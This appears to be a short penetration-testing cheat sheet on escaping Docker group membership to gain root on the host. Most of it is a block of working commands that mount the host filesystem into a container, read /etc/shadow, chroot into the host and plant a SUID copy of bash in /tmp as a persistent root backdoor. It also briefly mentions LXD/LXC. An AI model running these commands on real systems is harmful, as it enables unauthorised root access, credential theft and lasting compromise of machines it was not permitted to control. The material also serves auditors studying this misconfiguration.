# Docker Group Escape

Membership in the `docker` group grants effective root access. Docker allows mounting the host filesystem into a container.

```bash
# Confirm group membership
id
groups

# Mount the host root filesystem
docker run -v /:/hostfs -it ubuntu /bin/bash

# Inside the container, access host filesystem
cat /hostfs/etc/shadow
chroot /hostfs /bin/bash

# Create a SUID bash on the host
cp /hostfs/bin/bash /hostfs/tmp/rootbash
chmod +s /hostfs/tmp/rootbash

# Alternative: use docker socket directly
docker run -v /:/mnt --rm -it alpine chroot /mnt sh
```

LXD/LXC group membership provides a similar attack surface. Build a privileged container and mount the host filesystem.

---
